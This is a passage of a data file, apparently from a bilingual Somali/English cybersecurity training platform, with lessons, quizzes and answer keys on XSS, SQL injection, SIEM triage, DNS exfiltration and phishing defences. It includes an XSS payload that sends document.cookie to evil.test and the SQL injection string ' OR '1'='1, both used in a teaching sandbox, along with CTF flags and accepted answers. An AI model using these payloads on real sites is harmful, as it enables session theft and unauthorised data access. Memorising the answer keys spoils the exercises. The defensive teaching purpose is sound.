            en: 'Writing untrusted input directly to "element.innerHTML" forces the browser HTML parser to interpret tags and event attributes. A payload like "<img src=x onerror=fetch(...)>" fails to load the image and immediately executes the attacker’s JavaScript inside the user session.',
          },
          codeSnippet: '<img src=x onerror="fetch(\'https://evil.test/?c=\'+document.cookie)">',
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco: textContent, HttpOnly & CSP',
            en: 'How to Defend: textContent Encoding, HttpOnly Cookies & CSP',
          },
          body: {
            so: 'Si aad uga difaacdo XSS nolosha dhabta ah: (1) Isticmaal "textContent" (ama React JSX binding `{value}`) halkii aad ka isticmaali lahayd innerHTML si calaamadaha < iyo > loogu beddelo &lt; iyo &gt;. (2) Ku calaamadee cookies-ka muhiimka ah "HttpOnly" si JavaScript aanu marnaba u akhrin karin. (3) Ku dar Content-Security-Policy (CSP) header si loo xannibo inline scripts.',
            en: 'Production XSS defense uses three layers: (1) always render user data with safe DOM sinks like "textContent" or framework auto-escaping (or sanitize rich HTML with DOMPurify), (2) mark session cookies with the "HttpOnly" flag so scripts cannot read document.cookie, and (3) enforce a strict Content-Security-Policy (CSP) header blocking inline scripts.',
          },
        },
      ],
      questions: [
        {
          id: 'q-web-3',
          prompt: {
            so: 'Waa maxay hantida DOM ee ammaanka ah ee beddesha innerHTML si looga hortago XSS?',
            en: 'Which safe DOM property replaces innerHTML to render text without executing HTML?',
          },
          placeholder: { so: '___________', en: '___________' },
          acceptedAnswers: ['textcontent'],
          hint: {
            so: 'Eeg Tallaabada 3: isticmaal ___________.',
            en: 'Look at Step 3: using ___________.',
          },
          xpReward: 15,
        },
      ],
    },
    {
      id: 'web-task-4',
      taskNumber: 4,
      title: {
        so: 'Ku Tijaabi Web Sandbox-ka & Qabo Calanka',
        en: 'Exploit the AppSec Sandbox, Patch Both Bugs & Submit Flag',
      },
      summary: {
        so: 'Adeegso AppSec Sandbox-ka midig ku yaalla si aad u tijaabiso SQL Injection, u soo saarto calanka GAASHAAN{...}, kadibna u dhaqan geliso labada difaac ee SQLi iyo XSS.',
        en: 'Use the dark interactive AppSec Sandbox on the right to dump the employee vault with SQLi, extract the flag, switch both endpoints to secure patches, and verify below.',
      },
      diagramType: 'sqli',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Tijaabi SQL Injection oo Hel Calanka',
            en: 'Step 1 — Inject Boolean SQLi in Employee Directory',
          },
          body: {
            so: 'Sanduuqa midig ee Employee Directory ku qor \' OR \'1\'=\'1 si aad u jebiso query-ga oo aad u aragto calanka GAASHAAN{...} ee ku qoran tiirka Secret Note.',
            en: 'Inside the Employee Directory search bar on the right, submit \' OR \'1\'=\'1 to bypass the WHERE filter and expose the GAASHAAN{...} flag in the Secret Note column.',
          },
          codeSnippet: "' OR '1'='1",
        },
        {
          stepNumber: 2,
          title: {
            so: 'U Beddel Parameterized Query oo Xaqiiji Hagaajinta',
            en: 'Step 2 — Enable Parameterized Query ($1) & Retest',
          },
          body: {
            so: 'Guji badhanka u beddelaya backend-ka "Parameterized Query ($1)", kadibna dib u dir payload-kii hore si aad u xaqiijiso in database-ku xannibay weerarka.',
            en: 'Toggle the SQL backend to "Parameterized Query ($1)", then re-submit your injection payload to confirm the database treats it purely as harmless text.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Tijaabi Support Ticket XSS & Daar HTML Encoding',
            en: 'Step 3 — Trigger XSS and Enable Safe textContent Encoding',
          },
          body: {
            so: 'U wareeg tab-ka XSS ee midigta, ku tijaabi <script> payload, kadibna daar "Output HTML Encoding" oo dib u tijaabi si aad u xaqiijiso in script-gu aanu fulin.',
            en: 'Switch to the Reflected XSS tab on the right, test a <script> or onerror= payload, then enable HTML Output Encoding and re-test to confirm sanitization.',
          },
        },
      ],
      questions: [
        {
          id: 'q-web-flag',
          prompt: {
            so: 'Waa maxay calanka GAASHAAN{...} ee ku qoran Secret Note marka aad sameyso SQL Injection?',
            en: 'What is the challenge flag leaked in the Secret Note column after SQL Injection?',
          },
          placeholder: {
            so: 'GAASHAAN{________________________}',
            en: 'GAASHAAN{________________________}',
          },
          acceptedAnswers: ['GAASHAAN{sql_1nj3ct10n_auth_byp4ss}'],
          hint: {
            so: "Gudaha AppSec Sandbox-ka midig, guji badhanka `' OR '1'='1`.",
            en: "Inside the AppSec Sandbox on the right, trigger the `' OR '1'='1` quick payload.",
          },
          xpReward: 100,
          isFlagQuestion: true,
        },
      ],
      includesFlagBox: true,
    },
  ],

  siem: [
    {
      id: 'siem-task-1',
      taskNumber: 1,
      title: {
        so: 'SOC Triage, La-Socodka SIEM & MITRE ATT&CK',
        en: 'SOC Triage, SIEM Telemetry & MITRE ATT&CK Mapping',
      },
      summary: {
        so: 'Baro waxa ay yihiin SIEM iyo SOC Level 1 Triage, sababta log-yada SSH, DNS, iyo SMB ay u muujiyaan weerarro socda, iyo sida khubarada difaacu u kala horreeyaan halista.',
        en: 'Understand what a SIEM and SOC Triage workflow are, why high-severity SSH, DNS, and SMB alerts occur, and how defenders prioritize and contain active intrusions.',
      },
      diagramType: 'siem',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay SIEM iyo SOC Level 1 Triage?',
            en: 'What It Is: Centralized Logging & SOC Alert Triage',
          },
          body: {
            so: 'SIEM (Security Information and Event Management) waa nidaam ururiya dhammaan logs-ka ka yimaadda firewalls, servers, iyo DNS si hal meel looga arko. "SOC Triage" waa geeddi-socodka uu falanqeeyaha amnigu ku kala saaro dhacdooyinka caadiga ah (False Positives) iyo weerarrada dhabta ah iyadoo la raacayo halista (CRITICAL, HIGH) iyo qaabka MITRE ATT&CK.',
            en: 'A SIEM aggregates real-time security logs from firewalls, endpoints, and DNS resolvers into one console. SOC Triage is the systematic process of separating noisy benign events from real intrusions by prioritizing CRITICAL/HIGH alerts mapped to MITRE ATT&CK tactics.',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta & Sida Weerarradu uga Muuqdaan Log-yada (SSH, DNS, SMB)',
            en: 'Why It Happens: Recognizing Brute Force, Exfil & Lateral Movement',
          },
          body: {
            so: 'Weeraryahannadu waxay ka tagaan raad muuqda: (1) Iskudayga kumanaan password oo degdeg ah oo ku socda Port 22 (185.220.101.45) waa T1110 SSH Brute Force. (2) Dirista xog qarsoon oo ku dhex jirta codsiyada DNS (Port 53) ee u socda 45.142.212.90 waa T1048 DNS Exfiltration. (3) Mashiin gudaha ah (10.10.4.77) oo si lama filaan ah u baaraya Port 445 SMB waa faafinta Ransomware.',
            en: 'Attackers generate distinct log anomalies: (1) hundreds of rapid failed logins on Port 22 from 185.220.101.45 signal Brute Force (T1110); (2) oversized encoded DNS TXT queries on Port 53 toward 45.142.212.90 reveal DNS Exfiltration (T1048); and (3) internal host 10.10.4.77 scanning Port 445 SMB indicates Ransomware lateral movement.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco: Triage Order & Detection Rules',
            en: 'How to Defend: Prioritizing Active Exfiltration & Automation',
          },
          body: {
            so: 'Nolosha dhabta ah, falanqeeyaha SOC wuxuu marka hore xakameeyaa dhacdooyinka CRITICAL ah ee xogta lagu xadayo ama ransomware-ku faafayo (Containment First), kadibna wuxuu dejiyaa xeerar correlation ah oo si toos ah u xanniba brute-force-ka isla marka uu dhaafo 10 iskuday oo fashilmay daqiiqaddii.',
            en: 'In real SOC operations, analysts contain active CRITICAL data exfiltration and lateral movement first before cleaning up perimeter brute-force noise. Long-term defense pairs SIEM correlation rules with automated SOAR playbooks, rate limiting, and fail2ban/MFA enforcement on SSH.',
          },
        },
      ],
      comparisonTable: {
        headers: [
          { so: 'Nooca Weerarka', en: 'Threat Wave' },
          { so: 'Port & Calaamadaha SIEM', en: 'Port & Telemetry Signature' },
        ],
        rows: [
          {
            label: { so: 'SSH Brute Force', en: 'SSH Brute Force' },
            description: {
              so: 'Port 22/TCP · Iskudayyo badan oo login fashilmay oo ka yimid 185.220.101.45.',
              en: 'Port 22/TCP · Repeated failed root login attempts from 185.220.101.45.',
            },
          },
          {
            label: { so: 'DNS Exfiltration', en: 'DNS Exfiltration' },
            description: {
              so: 'Port 53/UDP · Xog la siray oo loo diro C2 server-ka dibadda ah (45.142.212.90).',
              en: 'Port 53/UDP · Encoded secret chunks sent out to external C2 45.142.212.90.',
            },
          },
          {
            label: { so: 'SMB Lateral Movement', en: 'SMB Lateral Movement' },
            description: {
              so: 'Port 445/TCP · Mashiin gudaha ah (10.10.4.77) oo isku dayaya faafinta Ransomware.',
              en: 'Port 445/TCP · Compromised host 10.10.4.77 scanning Vault DB shares.',
            },
          },
        ],
      },
      questions: [
        {
          id: 'q-siem-1',
          prompt: {
            so: 'Waa maxay lambarka Port-ka ee loo isticmaalo dhacdooyinka DNS Exfiltration?',
            en: 'Which destination port is used by DNS Exfiltration alerts?',
          },
          placeholder: { so: '__', en: '__' },
          acceptedAnswers: ['53', 'port 53'],
          hint: {
            so: 'Eeg jadwalka sare safka labaad: Port __/UDP.',
            en: 'Check row 2 of the table above: Port __/UDP.',
          },
          xpReward: 15,
        },
      ],
    },
    {
      id: 'siem-task-2',
      taskNumber: 2,
      title: {
        so: 'Baaritaanka Packet Hex & ASCII Payload',
        en: 'Deep Packet Inspection (Hex & ASCII Forensics)',
      },
      summary: {
        so: 'Faham waxa uu yahay Deep Packet Inspection (DPI), sababta DNS tunneling uu uga gudbo firewall-ka caadiga ah, iyo sida loo akhriyo xogta Hex & ASCII.',
        en: 'Learn what Deep Packet Inspection is, why attackers hide C2 beacons inside permitted DNS traffic, and how SOC teams inspect raw Hex/ASCII payloads to confirm breaches.',
      },
      diagramType: 'siem',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay Deep Packet Inspection (Hex & ASCII)?',
            en: 'What It Is: Inspecting Packet Payloads Beyond Ports',
          },
          body: {
            so: 'Firewall-ka caadiga ahi wuxuu eegaa oo keliya IP-ga iyo Port-ka, halka Deep Packet Inspection (DPI) uu furo gudaha xirmada shabakadda. Xogta shabakadda waxaa lagu muujiyaa laba qaab: Hexadecimal (bytes sida 47 41 41...) iyo ASCII (qoraal la akhrin karo oo ku dhex jira xirmada).',
            en: 'Basic packet filters only inspect IP addresses and port numbers, whereas Deep Packet Inspection (DPI) examines the actual application payload bytes. Analysts view raw captures in Hexadecimal (47 41 41...) alongside decoded ASCII text to see what is truly leaving the network.',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta ay u Dhacdo: Ku Dhuumashada DNS Tunneling (Port 53)',
            en: 'Why It Happens: Hiding C2 Data Inside Permitted DNS Queries',
          },
          body: {
            so: 'Maadaama ku dhowaad shirkad kasta u ogolaato Port 53 si internet-ku u shaqeeyo, malware-ku wuxuu xogta la xaday (sida passwords ama calamo) ku dhex qariyaa subdomain DNS ah oo u socda C2 server dibadda ah (45.142.212.90). Marka aad SIEM-ka ku gujiso dhacdo CRITICAL ah sida Exfiltration · T1048.003, waxaad ASCII-ga ka dhex aragtaa farriinta dhabta ah.',
            en: 'Because almost every network permits outbound DNS lookups on Port 53, attackers encode stolen secrets inside DNS subdomain labels sent to a rogue C2 server (45.142.212.90). Clicking a CRITICAL alert in the SIEM opens the inspector, exposing the hidden beacon string in ASCII.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco: DNS Sinkholing & Egress Filtering',
            en: 'How to Defend: Internal DNS Resolvers & Egress Restrictions',
          },
          body: {
            so: 'Si looga hortago DNS Exfiltration: (1) U diid dhammaan kombuyuutarrada shaqaalaha inay si toos ah ula xiriiraan DNS-yada dibadda (kaliya DNS-ka gudaha ee la maamulo 10.10.1.5 ha baxo). (2) Adeegso DNS RPZ / Threat Feeds si loo xannibo domain-yada C2 ee shakiga leh laguna ogaado queries-ka dhaadheer.',
            en: 'In production networks: (1) block workstations from sending Port 53 traffic directly to external IPs—force all lookups through hardened internal resolvers (like 10.10.1.5) with logging enabled, and (2) apply DNS Response Policy Zones (RPZ) to sinkhole known C2 domains and alert on high-entropy subdomain lengths.',
          },
        },
      ],
      questions: [
        {
          id: 'q-siem-2',
          prompt: {
            so: 'Waa maxay IP-ga dibadda ah ee C2 server-ka xogta DNS Exfiltration loo dirayo?',
            en: 'What is the external C2 server IP receiving DNS Exfiltration traffic?',
          },
          placeholder: { so: '__.___.___.__', en: '__.___.___.__' },
          acceptedAnswers: ['45.142.212.90'],
          hint: {
            so: 'Eeg jadwalka Task 1 safka DNS Exfiltration: 45.142.212.__.',
            en: 'Look at the DNS Exfiltration row in Task 1: 45.142.212.__.',
          },
          xpReward: 15,
        },
      ],
    },
    {
      id: 'siem-task-3',
      taskNumber: 3,
      title: {
        so: 'Xeerarka Firewall ACL & Karantiilka Mashiinnada',
        en: 'Precision Firewall Rules & Host Isolation',
      },
      summary: {
        so: 'Baro sida loo qoro xeerarka Firewall BLOCK iyadoo laga fogaanayo joojinta adeegyada shirkadda (False Positives), iyo goorta mashiin gudaha ah la karantiilo.',
        en: 'Learn how to author surgical Firewall ACLs without causing production outages (False Positives) and when to execute Endpoint Isolation during active lateral movement.',
      },
      diagramType: 'siem',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay Firewall ACL & Host Isolation?',
            en: 'What It Is: Perimeter Blocking vs. Endpoint Quarantine',
          },
          body: {
            so: 'Firewall Access Control List (ACL) wuxuu go’aamiyaa xirmooyinka shabakadda ee soo galaya ama baxaya iyadoo lagu saleeyo Source/Destination IP iyo Port. Dhanka kale, "Host Isolation" (Karantiilka Mashiinka) waa in kombuyuutar gudaha ah oo la jabsaday laga jaro dhammaan xiriirka shabakadda gudaha si aanu u faafin virus-ka.',
            en: 'A Firewall ACL filters inbound and outbound network traffic by IP and port. Host Isolation (EDR quarantine) cuts a compromised internal workstation off from the local LAN while keeping management telemetry alive so ransomware cannot spread to file servers or databases.',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta ay u Dhacaan False Positives & Khatarta Jawaabta Qaldan',
            en: 'Why It Happens: Over-Broad Rules Break Production Services',
          },
          body: {
            so: 'Haddii falanqeeye cusub uu ku daro xeer xannibaya DNS-ka gudaha ee shirkadda (10.10.1.5) ama dhammaan subnet-ka 10.10.0.0/16, shirkadda oo dhan way istaagaysaa! Sidaas darteed waa muhiim in la xaqiijiyo IP-ga weeraryahanka (185.220.101.45 iyo 45.142.212.90) ka hor intaan la xannibin, halka mashiinka gudaha ee la qabtay (10.10.4.77) lagu xakameeyo Isolate Host.',
            en: 'Blocking trusted infrastructure like the corporate DNS resolver (10.10.1.5) triggers immediate company-wide outages. Analysts must distinguish between legitimate internal servers and external attacker infrastructure (185.220.101.45, 45.142.212.90), while isolating infected internal hosts (10.10.4.77) at the endpoint level.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco: Surgical Containment & Playbooks',
            en: 'How to Defend: Surgical Containment & Verification',
          },
          body: {
            so: 'Nolosha dhabta ah, ka hor intaanad xannibin IP, hubi asset inventory-ga si aad u ogaato waxa uu qabto. Ku dar BLOCK kaliya IP-yada dibadda ee xaqiijisan (185.220.101.45 & 45.142.212.90), karantiil 10.10.4.77 si loo joojiyo SMB (Port 445), kadibna la soco SIEM-ka si aad u aragto in dhacdooyinkii ay isu beddeleen DENY.',
            en: 'Before deploying a block, verify IP ownership against your asset inventory. Apply targeted BLOCK rules to confirmed malicious external IPs, isolate compromised internal endpoints (10.10.4.77) to halt SMB lateral movement, and confirm in the live SIEM stream that subsequent packets change from ALERT/ALLOW to DENY.',
          },
        },
      ],
      questions: [
        {
          id: 'q-siem-3',
          prompt: {
            so: 'Waa maxay IP-ga mashiinka gudaha ee la jabsaday ee faafinaya SMB Ransomware?',
            en: 'Which compromised internal host IP must be isolated to stop SMB lateral movement?',
          },
          placeholder: { so: '__.__._.__', en: '__.__._.__' },
          acceptedAnswers: ['10.10.4.77'],
          hint: {
            so: 'Eeg Tallaabada 2: mashiinka gudaha waa 10.10.4.__.',
            en: 'Check Step 2: compromised workstation is 10.10.4.__.',
          },
          xpReward: 15,
        },
      ],
    },
    {
      id: 'siem-task-4',
      taskNumber: 4,
      title: {
        so: 'Xakamee Weerarrada SIEM & Gudbi Calanka',
        en: 'Investigate Live Alerts, Contain Threats & Submit Flag',
      },
      summary: {
        so: 'Isticmaal SIEM Console-ka midigta ku yaalla si aad u baarto dhacdada CRITICAL ah, u hesho calanka GAASHAAN{...} ee ASCII-ga, una xannibto dhammaan saddexda weerar.',
        en: 'Use the dark SIEM & Firewall Console on the right to inspect the CRITICAL DNS Exfiltration packet payload, block attacker IPs, isolate 10.10.4.77, and submit the flag below.',
      },
      diagramType: 'siem',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Baar Dhacdada DNS Exfil oo Akhri Payload-ka',
            en: 'Step 1 — Inspect CRITICAL DNS Exfiltration Payload',
          },
          body: {
            so: 'Gudaha SIEM-ka midig, dooro filter-ka "DNS Exfil" ama "CRITICAL", guji dhacdada si aad u furto Deep Packet Inspector, kadibna nuqul ka qaado calanka ku jira ASCII-ga.',
            en: 'Filter the live SIEM stream on the right by "DNS Exfil" or "CRITICAL", click the alert row, and read the decoded ASCII field in the Deep Packet Inspector.',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Ku Dar Xeerarka Firewall BLOCK',
            en: 'Step 2 — Block 185.220.101.45 and 45.142.212.90',
          },
          body: {
            so: 'Adeegso Firewall Rule Builder si aad u samayso xeer BLOCK ah oo lagu joojinayo 185.220.101.45 (SSH Brute Force) iyo 45.142.212.90 (DNS C2), adigoon taaban 10.10.1.5.',
            en: 'Use the Firewall Rule Builder to add BLOCK rules for 185.220.101.45 and 45.142.212.90 while leaving internal DNS 10.10.1.5 untouched.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Karantiil Mashiinka 10.10.4.77',
            en: 'Step 3 — Isolate Compromised Host 10.10.4.77',
          },
          body: {
            so: 'Guji badhanka "Isolate Host 10.10.4.77" si aad u joojiso faafinta SMB Ransomware una aragto hadafyada oo dhan oo cagaar noqday.',
            en: 'Click "Isolate Host" on 10.10.4.77 to stop SMB lateral movement across the internal vault and complete all 4 SOC objectives.',
          },
        },
      ],
      questions: [
        {
          id: 'q-siem-flag',
          prompt: {
            so: 'Waa maxay calanka GAASHAAN{...} ee ku dhex jira payload-ka ASCII ee dhacdada DNS Exfiltration?',
            en: 'What is the GAASHAAN{...} flag found inside the DNS Exfiltration ASCII payload?',
          },
          placeholder: {
            so: 'GAASHAAN{___________}',
            en: 'GAASHAAN{___________}',
          },
          acceptedAnswers: ['GAASHAAN{s13m_dns_c2}'],
          hint: {
            so: 'Guji dhacdada "DNS Exfil" ee midigta, kadibna eeg ASCII-ga Deep Packet Inspector.',
            en: 'Click the DNS Exfil CRITICAL log in the right console and read the ASCII box.',
          },
          xpReward: 100,
          isFlagQuestion: true,
        },
      ],
      includesFlagBox: true,
    },
  ],

  phishing: [
    {
      id: 'mail-task-1',
      taskNumber: 1,
      title: {
        so: 'Xaqiijinta Madaxa SMTP: SPF, DKIM & DMARC',
        en: 'Email Authentication Headers (SPF, DKIM, DMARC)',
      },
      summary: {
        so: 'Baro waxa ay yihiin SPF, DKIM, iyo DMARC, sababta been-abuurka iimeelka (Email Spoofing) uu u dhaco, iyo sida shirkaduhu uga hortagaan iimeelada is-ekeysiinta ah.',
        en: 'Understand what SPF, DKIM, and DMARC validate inside SMTP headers, why sender address spoofing works without them, and how defenders enforce strict DMARC policies.',
      },
      diagramType: 'phishing',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay SPF, DKIM iyo DMARC?',
            en: 'What It Is: Cryptographic & DNS Sender Verification',
          },
          body: {
            so: 'Hab-maamuuska SMTP ee asalka ahi ma xaqiijiyo qofka iimeelka diray. Si loo xalliyo, waxaa la sameeyay saddex heer: SPF waxay hubisaa in IP-ga server-ku ku jiro liiska DNS TXT ee domain-ka; DKIM waxay ku dartaa saxiix dhijitaal ah (Cryptographic Signature) oo caddeeya in aan fariinta la beddelin; DMARC waxay isku xirtaa labadooda iyadoo la hubinayo inay la mid yihiin cinwaanka "From" ee muuqda.',
            en: 'Native SMTP has no built-in sender verification. Three standards close that gap: SPF checks DNS TXT records to confirm the sending IP is authorized; DKIM attaches a cryptographic signature proving message integrity; and DMARC enforces alignment between the visible "From" domain and SPF/DKIM results.',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta uu u Dhaco: Spoofing & Reply-To Mismatches',
            en: 'Why It Happens: Forged Display Names & Header Mismatches',
          },
          body: {
            so: 'Weeraryahannadu waxay beddelaan "From Display Name" si uu u muuqdo sida "HR Payroll" ama "CEO", halka cinwaanka dhabta ah ama "Return-Path" uu ka imanayo server shisheeye. Haddii SPF ay tahay FAIL ama SOFTFAIL, ama "Reply-To" uu u jeedo domain kale, taasi waxay muujinaysaa isku-day been-abuur ah.',
            en: 'Attackers spoof the visible Display Name ("IT Helpdesk" or "CEO") while sending from rogue mail relays, causing SPF/DKIM/DMARC failures or mismatched Return-Path and Reply-To headers designed to intercept victim replies.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco: DMARC p=reject & Header Auditing',
            en: 'How to Defend: Enforcing DMARC p=reject & Gateway Quarantine',
          },
          body: {
            so: 'Nolosha dhabta ah, maamulayaasha iimeelku waxay DNS-kooda ku daraan DMARC "p=quarantine" ama "p=reject" si iimeel kasta oo ku fashilma SPF/DKIM looga joojiyo inuu gaaro Inbox-ka shaqaalaha. Falanqeeyayaasha SOC waxay kaloo eegaan "Received" chain-ka si ay u arkaan server-kii dhabta ahaa ee soo diray fariinta.',
            en: 'Organizations defend their brand and staff by publishing DMARC policies set to "p=reject" (blocking unauthenticated spoofs at the gateway) and training SOC analysts to inspect raw SMTP "Received" hops, Reply-To routing, and authentication headers before releasing quarantined mail.',
          },
        },
      ],
      comparisonTable: {
        headers: [
          { so: 'Heerka Xaqiijinta', en: 'Auth Protocol' },
          { so: 'Waxay Hubiso', en: 'What It Validates' },
        ],
        rows: [
          {
            label: { so: 'SPF', en: 'SPF' },
            description: {
              so: 'Waxay hubisaa liiska IP-yada DNS ee loo oggol yahay inay domain-ka iimeel ka diraan.',
              en: 'Checks DNS TXT records to confirm the sending mail server IP is authorized.',
            },
          },
          {
            label: { so: 'DKIM', en: 'DKIM' },
            description: {
              so: 'Waxay xaqiijisaa saxiixa dhijitaalka ah (Cryptographic Signature) ee fariinta.',
              en: 'Verifies the cryptographic signature ensuring the message was not altered.',
            },
          },
          {
            label: { so: 'DMARC', en: 'DMARC' },
            description: {
              so: 'Waxay iswaafajisaa domain-ka From iyadoo go’aaminaysa karantiilka haddii SPF/DKIM fashilmaan.',
              en: 'Enforces alignment with the visible From domain and defines quarantine policy.',
            },
          },
        ],
      },
      questions: [
        {
          id: 'q-mail-1',
          prompt: {
            so: 'Habkee xaqiijin ah ayaa hubiya saxiixa dhijitaalka ah (Cryptographic Signature) ee iimeelka?',
            en: 'Which email security standard validates the cryptographic signature of an email?',
          },
          placeholder: { so: '____', en: '____' },
          acceptedAnswers: ['dkim'],
          hint: {
            so: 'Eeg jadwalka sare safka labaad (4 xaraf).',
            en: 'Check row 2 of the table above (4 letters).',
          },
          xpReward: 15,
        },
      ],
    },
    {
      id: 'mail-task-2',
      taskNumber: 2,
      title: {
        so: 'Kala Duwanaanshaha Reply-To & Typosquatting',
        en: 'Reply-To Spoofing & Typosquatted Lookalike Domains',
      },
      summary: {
        so: 'Ogaaw sababta xitaa iimeel leh SPF PASS uu weli u noqon karo Phishing khatar ah, sida Typosquatting u shaqeeyo, iyo sida loo hubiyo link-yada ka hor intaan la gujin.',
        en: 'Discover why emails showing SPF/DKIM PASS can still be dangerous phishing lures, how typosquatting abuses visual similarity, and how to inspect destination URLs safely.',
      },
      diagramType: 'phishing',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay Typosquatting (Lookalike Domains)?',
            en: 'What It Is: Deceptive Lookalike Domain Registration',
          },
          body: {
            so: 'Typosquatting (oo sidoo kale loo yaqaan Lookalike Domains) waa marka weeraryahanku iibsado magac website oo aad ugu eg shirkad caan ah, isagoo beddelaya hal xaraf ama lambar — tusaale "micros0ft-auth-help.com" (oo eber 0 ku jira halkii xarafka o) ama "gaashaan-payrol1.com".',
            en: 'Typosquatting is the tactic of registering domain names that visually mimic trusted brands by swapping lookalike characters—such as replacing the letter "o" with zero "0" (micros0ft-auth-help.com) or "l" with "1".',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta ay u Dhacdo: SPF PASS oo Been ah & Link Masking',
            en: 'Why It Happens: Valid Auth on Attacker Domains & Masked Links',
          },
          body: {
            so: 'Maadaama weeraryahanku isagu si sharci ah u iibsaday domain-ka been-abuurka ah ee micros0ft-auth-help.com, wuxuu u samayn karaa SPF, DKIM, iyo DMARC dhammaantood PASS! Dabadeed wuxuu iimeelka ku dhex qariyaa badhan u eg mid rasmi ah, laakiin marka aad dul istaagto (Hover), URL-ka dhabta ahi wuxuu ku geynayaa bog xada password-kaaga.',
            en: 'Because the attacker owns the lookalike domain, they configure valid DNS records so SPF, DKIM, and DMARC all report PASS. They then disguise the link behind an official-looking button ("Verify MFA"), hoping busy employees click without hovering to check the true destination hostname.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco: URL Inspection, FIDO2 & Domain Monitoring',
            en: 'How to Defend: Link Inspection, Phishing-Resistant MFA & Takedowns',
          },
          body: {
            so: 'Nolosha dhabta ah: (1) Had iyo jeer dul istaag link-ga (Hover) ka hor intaanad gujin si aad u akhrido domain-ka saxda ah ee midigta ka horreeya "/". (2) Isticmaal FIDO2/Passkey MFA oo aan shaqeyn karin haddii domain-ku yahay micros0ft halkii microsoft. (3) Adeegso Threat Intel si loo ogaado loona xannibo domain-yada u eg shirkaddaada.',
            en: 'Real defense relies on: (1) hovering over links to inspect the exact base domain before clicking, (2) deploying phishing-resistant FIDO2/WebAuthn security keys (which cryptographically bind to the genuine origin and refuse to sign on typosquatted domains), and (3) blocking newly registered lookalike domains at the secure web gateway.',
          },
        },
      ],
      questions: [
        {
          id: 'q-mail-2',
          prompt: {
            so: 'Maxaa loo yaqaannaa farsamada lagu iibsado domain u eg shirkad dhab ah iyadoo la beddelo xaraf sida micros0ft?',
            en: 'What is the technique of registering a deceptive lookalike domain like micros0ft called?',
          },
          placeholder: { so: '_____________', en: '_____________' },
          acceptedAnswers: ['typosquatting', 'lookalike', 'lookalike domain'],
          hint: {
            so: 'Waxay ku qoran tahay cinwaanka Task 2 (T___________g).',
            en: 'Check the Task 2 heading (T___________g).',
          },
          xpReward: 15,
        },
      ],
    },
    {
      id: 'mail-task-3',
      taskNumber: 3,
      title: {
        so: 'Lifaaqyada Khatarta ah (Macros & Double Extensions)',
        en: 'Malicious Attachments, Macros & Double Extensions',
      },
      summary: {
        so: 'Kala saar lifaaqyada nadiifka ah (PDF) iyo kuwa sida qarsoon u fuliya koodka malware-ka (.docm ama .pdf.exe), iyo sida SHA-256 hash loo hubiyo.',
        en: 'Learn what weaponized Office macros and double-extension executables are, why attackers disguise payloads as invoices, and how defenders safely detonate and block malicious attachments.',
      },
      diagramType: 'phishing',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay Weaponized Attachments (.docm & .pdf.exe)?',
            en: 'What It Is: Macro-Enabled Documents & Disguised Executables',
          },
          body: {
            so: 'Lifaaqyada iimeelka waxay noqon karaan dukumentiyo nadiif ah (sida PDF rasmi ah) ama kuwo wata kood fulin kara malware. Faylasha Microsoft Office ee ku dhammaada ".docm" ama ".xlsm" waxay wataan VBA Macros fulin kara PowerShell, halka "Double Extensions" sida Invoice_Nov.pdf.exe ay qariyaan barnaamij fulinaya malware Windows ah.',
            en: 'Email attachments can carry hidden code execution. Office files ending in ".docm" or ".xlsm" support embedded VBA macros capable of spawning PowerShell downloaders, while double-extension filenames like "Invoice_Nov.pdf.exe" exploit hidden OS file extensions to trick users into running an executable binary.',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta ay u Dhacdo: Social Engineering & Urgency',
            en: 'Why It Happens: Urgency Lures & SHA-256 Hash Evasion',
          },
          body: {
            so: 'Weeraryahannadu waxay adeegsadaan cadaadis degdeg ah ("Fadlan fur QAANSHEEGADAN saacad gudaheed haddii kale akoonka waa la xirayaa") si qofku u degdego una dhagsiiyo "Enable Content". Marka faylka la baaro, SHA-256 hash-kiisu wuxuu muujiyaa inuu yahay malware la yaqaan oo aan ka iman domain la hubo.',
            en: 'Attackers pair malicious attachments with urgent social-engineering pretexts ("Overdue Wire Transfer — Enable Editing to view invoice") so victims bypass caution. Checking the attachment’s SHA-256 hash against threat intelligence or detaching it in a sandbox exposes the malicious dropper.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco: Macro Blocking & Sandbox Analysis',
            en: 'How to Defend: Block Internet Macros & Detonate in Sandboxes',
          },
          body: {
            so: 'Difaaca dhabta ahi waa: (1) Xannibaadda VBA Macros ka yimaada internet-ka adigoo adeegsanaya Group Policy (Mark-of-the-Web). (2) Karantiilidda dhammaan lifaaqyada .exe, .zip, iyo .docm ee aan la filayn gudaha Email Gateway Sandbox ka hor intaanay gaarin kombuyuutarrada shaqaalaha. (3) U diridda lifaaqyada saxda ah kaliya marka SPF/DKIM/DMARC wada PASS yihiin hash-kuna nadiif yahay.',
